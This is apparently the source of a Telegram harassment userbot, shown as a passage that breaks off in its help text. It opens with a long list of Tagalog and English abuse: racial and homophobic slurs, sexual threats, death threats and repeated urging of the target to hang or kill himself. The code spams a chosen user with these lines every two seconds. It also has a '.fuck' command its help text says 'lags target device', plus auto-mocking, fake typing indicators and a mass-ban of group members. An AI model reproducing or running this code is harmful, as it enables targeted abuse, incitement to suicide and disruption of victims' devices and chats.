    "want me to light ur body up with a gasoline can and fucking blow u up inflated faggot?",
    "ill dig ur grave for u to bleed in it bitch ass fucking dork", "slutty fucking retard",
    "1% na nga lang ng lakas ko ginagamit ko sayo hirap kapa rin? ganyan kaba talaga kahina aso ko",
    "hoy tabatchoy na bisaya kesa tulungan mo nalang magtanim ng palay sa bukid magulang mo e mas nauna mo pang kalabanin yung boss mo aso ko",
    "mali ka ata ng nilugaran dapat nasa basurahan ka negro di ka belong dito", "flooded by cuervo",
    "tanginamo sobrang bobo", "sumabay ka tanga", "suck mo dick ko sagad",
    "tae tae lang siguro laman ng utak mo ang bantot ba naman lumetra hshahahaa", "wala ka pala sa amo mo e kinginamo hoy",
    "hoy bobo flo flood kita tanga", "kilalanin mo binabangga mo bobo", "boss mo si cuervo okie", "tanginamo tamod kita",
    "tanginamo sasabay kapa", "whahahah bagong sibol ka palang final boss na agad kinalaban mo lait tuloy natamo mo",
    "whahahaha iyak di makaisa si obese god ba naman kinalaban niya e", "ano papalag ka sa amo mo",
    "gusto mo gawin kitang sex slave", "wala ka pala sa boss mo e", "broke boy ka gago", "slave lang kita wag kana umangal",
    "tanginamo nigga", "pahasa ka muna sa mga kabarro mo bago moko subukan nag mimistulang animal abusing laban natin dahil nagpapakahayop ka e",
    "kakantutin ko nanay mong maluwag", "tg gusto ligo ayaw? well understandable naman na sa itsura pa lang halatang maasim kang mataba ka",
    "bobo matulog kana", "haha tanginaka sabayan hoy", "malas mo hoy pinanganak ka lang para batuk-batukan rito sa tg",
    "wala ka ea mo sakin na", "baboy spotted", "isa kang banong tanga", "anong breed ng aso ka?", "game na bobo tanginamo kaa",
    "whahashahaha di moko kaya matulog ka nalang atabs", "kinginang baboy to pano ka tatagos e hindi ka nga gumagamit ng utak",
    "susubok ka pa e kitang kita naman yung agwat sa level naten hahahahaa", "cuervo amo mo wag kana umangal basura",
    "aapak apakan ko lang pagkatao mo hampas lupa", "palamunin ka lang tabatchoy uso exercise", "tanginamo tamod kita",
    "bugok ka tanga", "isa kang alipin ko haha", "wala ka ea mo sakin na", "slave lang kita wag kana umangal",
    "anong breed ng aso ka?", "ano papalag ka sa amo mo", "wag sana dashout pls",
    "tg gusto ligo ayaw? well understandable naman na sa itsura pa lang halatang maasim kang mataba ka",
    "wag ka ma stress baka mangayayat ka sa sobrang taba mo haha", "ano tanga flooded ka na haha",
    "mali ka ata ng nilugaran dapat nasa basurahan ka negro di ka belong dito", "batukan lang kita",
    "isa kang low level na tanga wag kanang umasang kaya moko hahaha", "sumabay ka tanga",
    "well ano pa nga ba aasahan ko sayo mahirap ka na nga uneducated pa bwshahahaq hampas lupa",
    "humanap ka ng tali sabay bigti mo sarili mo tutal wala ka namang silbi sa mundo", "bagal mo tanga", "wala ka tanga",
    "ahahahahahaha kahit ilang hampas lupa pa na kagaya mo isama mo di moko kakayanin nigga",
    "magbigti ka nalang kengkoy para mabawasan naman yung mga tanga sa mundo", "wala ka pala sa amo mo e kinginamo hoy",
    "susubok ka pa e kitang kita naman yung agwat sa level naten hahahahaa", "cuervo amo mo wag kana umangal basura",
    "hshahaha hoyy uso gumamit ng utak kung meron ka man wag puro tanong kay chatgpt kung anong gagawin retarded",
    "lugi mga transports sayo katumbas mo ba naman lahat ng taong dapat sasakay kapag naririyan ka e",
    "aapak apakan ko lang pagkatao mo hampas lupa", "broke boy ka gago",
    "kung ako sayo magpakamatay ka nalang wala kang mararating hoy pagiging pulube lang kababagsakan mo",
    "wala kang silbi sa mundo magpakamatay ka nalang", "ano haha", "hoy obese san ka na",
    "mag exercise ka naman para mabawasan fats ng katawan mo tabatchoy",
    "balita ko lagi mo raw inuubos mga ulam niyo sa isang araw ah? magtira ka naman baboy", "remember my name tanga",
    "cuervo on top", "hshahahaq tanginamo mahina lumapag ka naman nakikiliti lang ego ko sayong tanga ka e",
    "ano kaya mo paba bigback?", "napaka bagal mo mag type", "kaya pala napaka bobo mo taga mindanao ka pala hshahaha",
    "bobo ka haha di ka tatagos", "wag ka dash out hanggang umaga tayo dito", "hshahaha alipin lang kitang tanga ka",
    "whahahahaha san kana baboy walang wala na ba?", "isa kang low level na tanga wag kanang umasang kaya moko hahaha",
    "tanginamo sobrang bobo", "hahahaha di namamatay tong bot ko 24/7 to tanga wag kana umasa flooded kana bobo",
    "wala ka tanga", "kahit pity di ko nararamdaman sayong hampas lupa ka nandidiri ako sayo",
    "wala ka pala sa amo mo e kinginamo hoy", "whahashahaha di moko kaya matulog ka nalang atabs",
    "kakantutin ko nanay mong maluwag", "slave kita bano", "boss mo si cuervo okie", "d.o kana bobo unstoppable to",
    "bisakol putanginamo", "dilaan mo sapatos ko bigback",
    "kung ako sayo magpakamatay ka nalang wala kang mararating hoy pagiging pulube lang kababagsakan mo",
    "tanginamo nigga", "susubok ka pa e kitang kita naman yung agwat sa level naten hahahahaa",
    "balita ko lagi mo raw inuubos mga ulam niyo sa isang araw ah? magtira ka naman baboy", "san kana bobo",
    "papalag kapang tanga ka?", "cuervo amo mo wag kana umangal basura", "aapak apakan ko lang pagkatao mo hampas lupa",
    "palamunin ka lang tabatchoy uso exercise", "tanginamo tamod kita", "bugok ka tanga", "isa kang alipin ko haha",
    "wala ka ea mo sakin na", "slave lang kita wag kana umangal", "anong breed ng aso ka?", "ano papalag ka sa amo mo",
    "wag sana dashout pls", "tg gusto ligo ayaw? well understandable naman na sa itsura pa lang halatang maasim kang mataba ka",
    "wag ka ma stress baka mangayayat ka sa sobrang taba mo haha", "ano tanga flooded ka na haha",
    "mali ka ata ng nilugaran dapat nasa basurahan ka negro di ka belong dito", "batukan lang kita",
    "isa kang low level na tanga wag kanang umasang kaya moko hahaha", "sumabay ka tanga",
    "well ano pa nga ba aasahan ko sayo mahirap ka na nga uneducated pa bwshahahaq hampas lupa",
    "humanap ka ng tali sabay bigti mo sarili mo tutal wala ka namang silbi sa mundo", "bagal mo tanga", "wala ka tanga",
    "ahahahahahaha kahit ilang hampas lupa pa na kagaya mo isama mo di moko kakayanin nigga",
    "magbigti ka nalang kengkoy para mabawasan naman yung mga tanga sa mundo", "wala ka pala sa amo mo e kinginamo hoy",
    "susubok ka pa e kitang kita naman yung agwat sa level naten hahahahaa", "cuervo amo mo wag kana umangal basura",
    "hshahaha hoyy uso gumamit ng utak kung meron ka man wag puro tanong kay chatgpt kung anong gagawin retarded",
    "lugi mga transports sayo katumbas mo ba naman lahat ng taong dapat sasakay kapag naririyan ka e",
    "aapak apakan ko lang pagkatao mo hampas lupa", "broke boy ka gago",
    "kung ako sayo magpakamatay ka nalang wala kang mararating hoy pagiging pulube lang kababagsakan mo",
    "wala kang silbi sa mundo magpakamatay ka nalang", "ano haha", "hoy obese san ka na",
    "mag exercise ka naman para mabawasan fats ng katawan mo tabatchoy",
    "balita ko lagi mo raw inuubos mga ulam niyo sa isang araw ah? magtira ka naman baboy", "remember my name tanga",
    "cuervo on top", "hshahahaq tanginamo mahina lumapag ka naman nakikiliti lang ego ko sayong tanga ka e",
    "ano kaya mo paba bigback?", "napaka bagal mo mag type", "kaya pala napaka bobo mo taga mindanao ka pala hshahaha",
    "bobo ka haha di ka tatagos", "wag ka dash out hanggang umaga tayo dito", "hshahaha alipin lang kitang tanga ka",
    "whahahahaha san kana baboy walang wala na ba?", "isa kang low level na tanga wag kanang umasang kaya moko hahaha",
    "tanginamo sobrang bobo", "hahahaha di namamatay tong bot ko 24/7 to tanga wag kana umasa flooded kana bobo",
    "wala ka tanga", "kahit pity di ko nararamdaman sayong hampas lupa ka nandidiri ako sayo",
    "wala ka pala sa amo mo e kinginamo hoy", "whahashahaha di moko kaya matulog ka nalang atabs",
    "kakantutin ko nanay mong maluwag", "slave kita bano", "boss mo si cuervo okie", "d.o kana bobo unstoppable to",
    "bisakol putanginamo", "dilaan mo sapatos ko bigback",
    "kung ako sayo magpakamatay ka nalang wala kang mararating hoy pagiging pulube lang kababagsakan mo",
    "tanginamo nigga", "susubok ka pa e kitang kita naman yung agwat sa level naten hahahahaa",
    "balita ko lagi mo raw inuubos mga ulam niyo sa isang araw ah? magtira ka naman baboy", "san kana bobo",
    "papalag kapang tanga ka?", "suck mo dick ko sagad", "haha tanginaka sabayan hoy", "mag pakamatay ka na lang",
    "d.o kana bobo unstoppable to", "bagalan ko? haha", "wag ka d.o hoy", "ano hoy iisa ka", "say ah lamutakin mo burat ko",
    "slave kita bano", "ballistic vest yang acne mo haha", "t-type kapa bobo wag na", "wag ka lihis saken haha",
    "wala ka tanga", "wala kang silbi", "masarap ba tite ko? haha", "ian eut ys", "putangina naman sinayang mo oras ko",
    "tandaan mo slave lang kita", "susubok kapa sa boss mo?", "ready ka na ba mamatay", "hahahahahaha", "keep trying",
    "ano obese", "retard kaba?", "bagal mo tanga", "game na bobo tanginamo kaa", "wala ka sakin gago hahahaha",
    "ambobo mo e", "sisipain ko mukha mo eh", "ready ka na ba mamatay", "slave lang kita tanginamo kang bisugo ka",
    "bata kita okie", "bugok ka tanga", "say ah lamutakin mo burat ko", "dilaan mo sapatos ko gago", "ako nasa itaas mo",
    "hinahatak lang kita sa kailaliman", "nabugbog ka tuloy haha", "isa kang banong tanga", "bano tanginamo cuervo on top",
    "hawak kita sa leeg", "kala talaga ni tanga kaya nya makipag sabayan sakin", "inaapak apakan ko lang pag ka tao mo",
    "isa kang oily obese", "tanginamo ka palakas kapa slow typer", "wala ka tanga", "shahsahsah di makasabay",
    "cuervo amo mo", "d.o na si gago", "suck mo dick ko rn", "sa susunod wag moko galitin ha tanginaka",
    "d.o na yan si gago??", "ano on top ka? sa burat ko", "aspin lang kita hayuf ka", "ano na hoy",
    "pakamatay ka nalang pls", "sex slave lang kita", "bisakol pala to e", "tanginamo mahina",
    "kilalanin mo binabangga mo bobo", "tanginamo kengkoy bigti ka nalang", "subo mo tite ko tanga",
    "gusto mo ba hampasin ko ngalangala mo kang tarantado ka?", "ano papalag ka sa amo mo", "aspin lang kita",
    "hoy di ko makita chat mo haha", "mag pakamatay ka na lang", "ano hoy iisa ka", "putangina naman sinayang mo oras ko",
    "tanginamo tamod kita", "wala ka nigga", "lulumpuhin kitang gago ka", "isa kang uod na inaapak apakan",
    "remember my name tanga", "kala mo tatagos ka saken haha", "tanginamoka mag mukmok ka nalang sa bahay niyo",
    "palag palag palag", "ako ang boss amo mo", "kung ako saiyo mag q-quit tg nalang ako", "batukan lang kita",
    "isa kang mangmang", "hoy tabachoy lapag na", "subo mo na rin tite ko bagal mo e", "bawal matulog dito tanga",
    "wag kana pumalag", "ligo ayaw puro social media?", "apaka bagal mo", "tangina wala na?", "antanga mo",
    "ambobo mo e", "tanginamo san kana", "wala ka tanga", "wala ka naman pala e", "wag kana pumalag",
    "sarap mo batukan", "hahahaha", "suck mo dick ko gago fatass", "fight back dork", "sanaol wack",
    "tandaan mo ako boss amo mo", "haha labas mo pagiging ranter mo kengkoy", "kakatayin ko lang ang pamilya mo",
    "broke boi wag ka mag d.o", "isa kang animal", "tahol ka nang tahol", "di ka mananalo saken kengkoy",
    "papalag kapang tanga ka?", "ganito ba pag malakas?? haha", "wag ka dash out hanggang umaga tayo dito",
    "tanginamo bading", "bobo di mo ako kaya cuervo on top", "kung ako saiyo mag q-quit tg nalang ako",
    "ano tanga kaya mo pa?", "di makaisa", "hoy taba gising na", "tanginamo sobrang bobo", "isa kang bobo",
    "bano ka talaga eh ahhah", "tanginamoka kala mo makaka sabay ka saken?", "bobo", "hoy bobo flo flood kita tanga",
    "isa kang uod na inaapak apakan", "gusto mo ba hampasin ko ngalangala mo kang tarantado ka?",
    "bisakol putanginamo", "lamutakin mo bayag ko", "suck mo dick ko rn", "sabay naman sana jan hoy",
    "isa kang banong tanga", "wag ka lilihis haha", "suck mo dick ko gago fatass", "hoy taba gising na",
    "bisakol putanginamo", "sigbin spotted", "bata kita okie", "ganito ba pag malakas?? haha", "wala ka pala sa amo mo e",
    "ligo ayaw puro social media?", "ano na tanginamoka slave", "anong breed ng aso ka?", "hoy tanga lumapag ka haha",
    "flooded by cuervo", "gusto mo ng skincare brokeboy? haha", "tanginamoka kala mo makaka sabay ka saken?",
    "susubok kapa sa boss mo?", "dilaan mo sapatos ko gago", "sumabay ka tanga", "cute mo tabachoy", "tanginamo nigga",
    "cuervo on top king ina ka", "suck mo dick ko sagad", "nice try piliin mo kinakalaban mo tanga", "tahol ka nang tahol",
    "bobo matulog kana", "di ko makita chat mo mb", "bobo di mo ako kaya cuervo on top", "wala ka naman pala e",
    "tanginamo kengkoy bigti ka nalang", "kaya mo ba ako sabayan?", "tandaan mo ako boss amo mo", "d.o na yan si gago??",
    "tanginamo sasabay kapa", "di makaisa", "tanginamo tamod kita", "nice try piliin mo kinakalaban mo tanga",
    "wag ka d.o hoy", "gusto mo gawin kitang sex slave", "d.o na si gago", "sarap mo batukan",
    "papalag kapang tanga ka?", "ako nasa itaas mo", "napaka bagal mo mag type", "tanginamo san kana", "cuervo amo mo",
    "anong breed ng aso ka?", "fight back dork", "wala ka nigga", "bawal matulog dito tanga",
    "tanginamoka mag mukmok ka nalang sa bahay niyo", "tangina wala na?", "hoy tanga lumapag ka haha",
    "tanginamo ka palakas kapa slow typer", "hoy bobo flo flood kita tanga", "wala ka ea mo sakin na", "batukan lang kita",
    "cuervo on top bobo", "kilalanin mo binabangga mo bobo", "tandaan mo ako boss amo mo", "kakatayin ko lang ang pamilya mo",
    "d.o kana tanginamo slow typer", "isa kang abnormal na tao", "remember my name tanga", "wala ka ea mo sakin na",
    "wala ka naman pala e", "ako ang boss amo mo", "lesson and learn wag maging tanga", "pag kakantutin kita 24/7",
    "san kana bobo", "sumabay ka tanga", "hinahatak lang kita sa kailaliman", "bobo ka haha di ka tatagos",
    "lesson and learn wag maging tanga", "tanginamong malnourished ka"
]

INDICATOR_ACTIONS = [
    SendMessageTypingAction(),
    SendMessageRecordVideoAction(),
    SendMessageRecordAudioAction(),
    SendMessageUploadAudioAction(progress=0),
    SendMessageUploadVideoAction(progress=0),
    SendMessageUploadPhotoAction(progress=0),
    SendMessageChooseStickerAction(),
    SendMessageGamePlayAction(),
    SendMessageChooseContactAction(),
    SendMessageGeoLocationAction(),
    SendMessageUploadDocumentAction(progress=0),
]

client = TelegramClient(SESSION_NAME, API_ID, API_HASH)

SPAM_TASKS = {}
AE_TARGETS = {}
AUTO_MOCK = {}
AUTO_REACT = {}
COPY_USER = {}


def up():
    d = int((datetime.now(timezone.utc) - START_TIME).total_seconds())
    days, d = divmod(d, 86400)
    hrs, d = divmod(d, 3600)
    mins, secs = divmod(d, 60)
    parts = []
    if days:
        parts.append(f"{days}d")
    if hrs:
        parts.append(f"{hrs}h")
    if mins:
        parts.append(f"{mins}m")
    parts.append(f"{secs}s")
    return " ".join(parts)


async def safe_delete(event):
    try:
        await event.delete()
    except Exception:
        pass


def user_id_of(user):
    if hasattr(user, "id") and user.id:
        return user.id
    if hasattr(user, "user_id") and user.user_id:
        return user.user_id
    if hasattr(user, "channel_id") and user.channel_id:
        return user.channel_id
    return None


def match_entity(entity, query):
    if not entity:
        return False
    q = query.lstrip("@").lower()
    uname = (getattr(entity, "username", None) or "").lower()
    if uname and (q == uname or q == ("@" + uname)):
        return True
    eid = str(getattr(entity, "id", ""))
    if eid and (q == eid or q.lstrip("-") == eid.lstrip("-")):
        return True
    first = (getattr(entity, "first_name", None) or "").lower()
    last = (getattr(entity, "last_name", None) or "").lower()
    full = (first + " " + last).strip()
    if q == first or q == last or q == full:
        return True
    return False


class SimpleUser:
    def __init__(self, user_id):
        self.id = user_id
        self.username = None
        self.first_name = str(user_id)
        self.last_name = ""


def extract_mention_id(text):
    if not text:
        return None
    m = re.search(r"tg://user\?id=(\d+)", text)
    if m:
        return int(m.group(1))
    return None


async def resolve_user(event, target):
    q = str(target).strip()
    if not q:
        return None

    mention_id = extract_mention_id(q)
    if mention_id:
        try:
            ent = await client.get_entity(mention_id)
            if ent:
                return ent
        except Exception:
            pass
        return SimpleUser(mention_id)

    q_clean = q.lstrip("@")
    if q_clean.lower() in ("me", "self"):
        try:
            return await client.get_me()
        except Exception:
            return None
    if q_clean.lstrip("-").isdigit():
        uid = int(q_clean)
        try:
            ent = await client.get_entity(uid)
            if ent:
                return ent
        except Exception:
            pass
        return SimpleUser(uid)
    candidates = [q]
    if not q.startswith("@"):
        candidates.append("@" + q)
    for cand in candidates:
        try:
            ent = await client.get_entity(cand)
            if ent:
                return ent
        except Exception:
            pass
    try:
        async for d in client.iter_dialogs():
            if match_entity(d.entity, q_clean):
                return d.entity
    except Exception:
        pass
    try:
        async for p in client.iter_participants(event.chat_id, aggressive=True):
            if match_entity(p, q_clean):
                return p
    except Exception:
        pass
    try:
        reply = await event.get_reply_message()
        if reply:
            sender = await reply.get_sender()
            if sender and (match_entity(sender, q_clean) or str(sender.id) == q_clean):
                return sender
    except Exception:
        pass
    try:
        async for m in client.iter_messages(event.chat_id, limit=300):
            sender = None
            try:
                sender = await m.get_sender()
            except Exception:
                sender = m.sender
            if match_entity(sender, q_clean):
                return sender
    except Exception:
        pass
    return None


def mention_html(user, placeholder=None):
    uid = user_id_of(user)
    if uid is None:
        return html.escape(placeholder or DEFAULT_LABEL)

    if placeholder:
        label = placeholder
    elif getattr(user, "username", None):
        label = "@" + user.username
    else:
        first = getattr(user, "first_name", None) or ""
        last = getattr(user, "last_name", None) or ""
        label = (first + " " + last).strip() or str(uid)

    label = html.escape(label, quote=True)
    return f'<a href="tg://user?id={uid}">{label}</a>'


def ta_ng_ina(text):
    out = []
    for i, ch in enumerate(text):
        if ch.isalpha():
            out.append(ch.upper() if i % 2 == 0 else ch.lower())
        else:
            out.append(ch)
    return "".join(out)


def cancel_key(chat_id, key):
    task = SPAM_TASKS.pop((chat_id, key), None)
    if task:
        task.cancel()
    return task


def cancel_all_chat(chat_id):
    keys = [k for k in SPAM_TASKS if k[0] == chat_id]
    for k in keys:
        task = SPAM_TASKS.pop(k, None)
        if task:
            task.cancel()


def clear_auto_chat(chat_id, which=None):
    if which is None or which == "am":
        for k in list(AUTO_MOCK.keys()):
            if k[0] == chat_id:
                AUTO_MOCK.pop(k, None)
    if which is None or which == "r":
        AUTO_REACT.clear()
    if which is None or which == "c":
        for k in list(COPY_USER.keys()):
            if k[0] == chat_id:
                COPY_USER.pop(k, None)
    if which is None or which == "ae":
        for k in list(AE_TARGETS.keys()):
            if k[0] == chat_id:
                AE_TARGETS.pop(k, None)


async def send_reaction(event, emoji):
    await client(
        SendReactionRequest(
            peer=event.chat_id,
            msg_id=event.id,
            reaction=[ReactionEmoji(emoticon=emoji)],
        )
    )


def is_emoji(tok):
    if ":" in tok:
        return False
    if tok.startswith("@") or tok.startswith("+") or tok.startswith("-"):
        return False
    if tok.isdigit():
        return False
    if any(c.isalnum() for c in tok):
        return False
    if not any(ord(c) > 0x2600 for c in tok):
        return False
    return True


def pick_label_emoji(g2, g3):
    if g2 and g3:
        if is_emoji(g2) and not is_emoji(g3):
            return g3, g2
        return g2, g3
    if g2:
        if is_emoji(g2):
            return DEFAULT_LABEL, g2
        return g2, DEFAULT_EMOJI
    return DEFAULT_LABEL, DEFAULT_EMOJI


async def simulate_typing_loop(chat_id):
    idx = 0
    while True:
        try:
            action = INDICATOR_ACTIONS[idx % len(INDICATOR_ACTIONS)]
            await client(SetTypingRequest(peer=chat_id, action=action))
            idx += 1
            for _ in range(3):
                await asyncio.sleep(1.0)
                await client(SetTypingRequest(peer=chat_id, action=action))
        except asyncio.CancelledError:
            try:
                await client(SetTypingRequest(peer=chat_id, action=SendMessageCancelAction()))
            except Exception:
                pass
            return
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds + 1)
        except Exception as e:
            print(f"indicator loop: {e}")
            await asyncio.sleep(2.0)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.fuck\s+(\S+)(?:\s+(\S+))?(?:\s+(\S+))?$"))
async def fuck_cmd(event):
    target_str = event.pattern_match.group(1)
    g2 = event.pattern_match.group(2)
    g3 = event.pattern_match.group(3)
    label, emoji = pick_label_emoji(g2, g3)
    try:
        user = await resolve_user(event, target_str)
    except Exception as e:
        print(f"fuck: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"fuck: no user {target_str}")
        await safe_delete(event)
        return

    mention = mention_html(user, label)
    chat_id = event.chat_id
    cancel_key(chat_id, "fuck")

    async def spam():
        try:
            while True:
                await client.send_message(
                    chat_id,
                    f"{CRASH_TEXT} {mention} {emoji}",
                    parse_mode="html",
                )
                await asyncio.sleep(2.0)
        except asyncio.CancelledError:
            return
        except Exception as e:
            print(f"fuck loop: {e}")

    SPAM_TASKS[(chat_id, "fuck")] = asyncio.create_task(spam())
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.ar\s+(\S+)(?:\s+(\S+))?(?:\s+(\S+))?$"))
async def ar_cmd(event):
    target_str = event.pattern_match.group(1)
    g2 = event.pattern_match.group(2)
    g3 = event.pattern_match.group(3)
    label, emoji = pick_label_emoji(g2, g3)

    try:
        user = await resolve_user(event, target_str)
    except Exception as e:
        print(f"ar: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"ar: no user {target_str}")
        await safe_delete(event)
        return

    mention = mention_html(user, label)
    chat_id = event.chat_id
    cancel_key(chat_id, "ar")

    async def spam():
        try:
            while True:
                if not WORDLIST:
                    return
                line = html.escape(random.choice(WORDLIST))
                await client.send_message(chat_id, f"{line} {mention} {emoji}", parse_mode="html")
                await asyncio.sleep(2.0)
        except asyncio.CancelledError:
            return
        except Exception as e:
            print(f"ar loop: {e}")

    SPAM_TASKS[(chat_id, "ar")] = asyncio.create_task(spam())
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.m(?:\s|$)"))
async def m_cmd(event):
    raw = event.raw_text
    body = raw[2:].strip()
    if not body or "," not in body:
        await safe_delete(event)
        return

    emoji = DEFAULT_EMOJI
    toks = body.split()
    if len(toks) >= 2 and is_emoji(toks[-1]):
        emoji = toks[-1]
        idx = body.rfind(toks[-1])
        body = body[:idx].rstrip()

    segments = [s.strip() for s in body.split(",") if s.strip()]
    if not segments:
        await safe_delete(event)
        return

    targets = []
    for seg in segments:
        parts = seg.split(None, 1)
        first = parts[0]
        ph = parts[1].strip() if len(parts) > 1 else None
        user = None
        try:
            user = await resolve_user(event, first)
        except Exception as e:
            print(f"m: resolve '{first}' err - {e}")
        if not user:
            print(f"m: '{first}' not a user, skipping")
            continue
        targets.append([user, ph])

    if not targets:
        print("m: no targets")
        await safe_delete(event)
        return

    if len(targets) > 3:
        targets = targets[:3]

    mentions = [mention_html(u, ph) for u, ph in targets]
    mention_str = " ".join(mentions)
    chat_id = event.chat_id
    cancel_key(chat_id, "m")

    async def spam():
        try:
            while True:
                if not WORDLIST:
                    return
                line = html.escape(random.choice(WORDLIST))
                await client.send_message(
                    chat_id,
                    f"{line} {mention_str} {emoji}",
                    parse_mode="html",
                )
                await asyncio.sleep(2.0)
        except asyncio.CancelledError:
            return
        except Exception as e:
            print(f"m loop: {e}")

    SPAM_TASKS[(chat_id, "m")] = asyncio.create_task(spam())
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.sl\s+(\S+)(?:\s+(\S+))?(?:\s+(\S+))?$"))
async def sl_cmd(event):
    target_str = event.pattern_match.group(1)
    g2 = event.pattern_match.group(2)
    g3 = event.pattern_match.group(3)
    label, emoji = pick_label_emoji(g2, g3)

    try:
        user = await resolve_user(event, target_str)
    except Exception as e:
        print(f"sl: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"sl: no user {target_str}")
        await safe_delete(event)
        return

    mention = mention_html(user, label)
    chat_id = event.chat_id
    cancel_key(chat_id, "sl")

    async def spam():
        try:
            while True:
                if not WORDLIST:
                    return
                line = html.escape(random.choice(WORDLIST))
                await client.send_message(chat_id, f"{line} {mention} {emoji}", parse_mode="html")
                await asyncio.sleep(2.0)
        except asyncio.CancelledError:
            return
        except Exception as e:
            print(f"sl loop: {e}")

    SPAM_TASKS[(chat_id, "sl")] = asyncio.create_task(spam())
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.am\s+(\S+)(?:\s+(\S+))?$"))
async def am_cmd(event):
    target = event.pattern_match.group(1)
    placeholder = event.pattern_match.group(2)
    try:
        user = await resolve_user(event, target)
    except Exception as e:
        print(f"am: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"am: no user {target}")
        await safe_delete(event)
        return
    uid = user_id_of(user)
    if uid is None:
        print(f"am: no uid for {target}")
        await safe_delete(event)
        return
    AUTO_MOCK[(event.chat_id, uid)] = placeholder
    print(f"am on {uid} chat={event.chat_id} label={placeholder}")
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.ae(?:\s|$)"))
async def ae_cmd(event):
    parts = event.raw_text.split()
    if len(parts) < 2:
        await safe_delete(event)
        return
    target = parts[1]
    try:
        user = await resolve_user(event, target)
    except Exception as e:
        print(f"ae: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"ae: no user {target}")
        await safe_delete(event)
        return
    uid = user_id_of(user)
    if uid is None:
        print(f"ae: no uid for {target}")
        await safe_delete(event)
        return
    AE_TARGETS[(event.chat_id, uid)] = True
    print(f"ae on {uid} chat={event.chat_id}")
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.r(?:\s|$)"))
async def r_cmd(event):
    parts = event.raw_text.split()
    if len(parts) < 3:
        await safe_delete(event)
        return
    target, emoji = parts[1], parts[2]
    try:
        user = await resolve_user(event, target)
    except Exception as e:
        print(f"r: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"r: no user {target}")
        await safe_delete(event)
        return
    uid = user_id_of(user)
    if uid is None:
        print(f"r: no uid for {target}")
        await safe_delete(event)
        return
    AUTO_REACT[uid] = emoji
    print(f"r on {uid} = {emoji} (global)")
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.c(?:\s|$)"))
async def c_cmd(event):
    parts = event.raw_text.split()
    if len(parts) < 2:
        await safe_delete(event)
        return
    target = parts[1]
    try:
        user = await resolve_user(event, target)
    except Exception as e:
        print(f"c: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"c: no user {target}")
        await safe_delete(event)
        return
    uid = user_id_of(user)
    if uid is None:
        print(f"c: no uid for {target}")
        await safe_delete(event)
        return
    COPY_USER[(event.chat_id, uid)] = True
    print(f"c on {uid} chat={event.chat_id}")
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.sc(?:\s|$)"))
async def sc_cmd(event):
    parts = event.raw_text.split(maxsplit=3)
    if len(parts) < 3:
        await safe_delete(event)
        return
    target = parts[1]
    if len(parts) == 4:
        placeholder = parts[2]
        text = parts[3]
    else:
        placeholder = None
        text = parts[2]
    try:
        user = await resolve_user(event, target)
    except Exception as e:
        print(f"sc: {e}")
        await safe_delete(event)
        return
    if not user:
        print(f"sc: no user {target}")
        await safe_delete(event)
        return
    mention = mention_html(user, placeholder)
    text_esc = html.escape(text)
    chat_id = event.chat_id
    cancel_key(chat_id, "sc")

    async def spam():
        try:
            while True:
                await client.send_message(chat_id, f"{text_esc} {mention}", parse_mode="html")
                await asyncio.sleep(2.0)
        except asyncio.CancelledError:
            return
        except Exception as e:
            print(f"sc loop: {e}")

    SPAM_TASKS[(chat_id, "sc")] = asyncio.create_task(spam())
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.i(?:\s|$)"))
async def i_cmd(event):
    chat_id = event.chat_id
    cancel_key(chat_id, "i")
    task = asyncio.create_task(simulate_typing_loop(chat_id))
    SPAM_TASKS[(chat_id, "i")] = task
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.massban$"))
async def massban_cmd(event):
    chat_id = event.chat_id
    await safe_delete(event)
    try:
        me = await client.get_me()
        banned = 0
        async for p in client.iter_participants(chat_id, aggressive=True):
            if p.id == me.id:
                continue
            if isinstance(p.participant, (ChannelParticipantAdmin, ChannelParticipantCreator)):
                continue
            try:
                await client(EditBannedRequest(
                    chat_id,
                    p.id,
                    ChatBannedRights(until_date=None, view_messages=True)
                ))
                banned += 1
                await asyncio.sleep(0.2)
            except Exception as e:
                print(f"massban {p.id}: {e}")
        print(f"massban done, {banned} kicked in {chat_id}")
    except Exception as e:
        print(f"massban: {e}")


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.ping$"))
async def ping_cmd(event):
    await safe_delete(event)
    try:
        t0 = time.time()
        msg = await client.send_message(event.chat_id, "Pinging...")
        ms = (time.time() - t0) * 1000
        await msg.edit(f"ping {ms:.0f}ms | uptime {up()}")
    except Exception as e:
        print(f"ping: {e}")


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.t(?:\s+(\S+))?$"))
async def t_cmd(event):
    arg = event.pattern_match.group(1)
    chat_id = event.chat_id
    if arg:
        key = arg.lower()
        if key in ("am", "r", "c", "ae"):
            clear_auto_chat(chat_id, key)
        else:
            cancel_key(chat_id, key)
    else:
        cancel_all_chat(chat_id)
        clear_auto_chat(chat_id)
    await safe_delete(event)


@client.on(events.NewMessage(outgoing=True, pattern=r"^\.h$"))
async def help_cmd(event):
    text = (
        f"uptime {up()}\n"
        f"\n"
        f"[ spam ]\n"
        f"  .fuck <user> [label] [emoji]  lags target device\n"
        f"  .ar   <user> [label] [emoji]  spam target with wordlist\n"
        f"  .sl   <user> [label] [emoji]  spam target with wordlist\n"
        f"  .m    <see below>\n"
        f"  .sc   <user> [label] <text>   spam target with custom text\n"
        f"\n"
        f"[ auto ]  (run again to add more targets)\n"
        f"  .am <user> [label]      mocks target text\n"
        f"  .ae <user>              auto reply to target with wordlist\n"
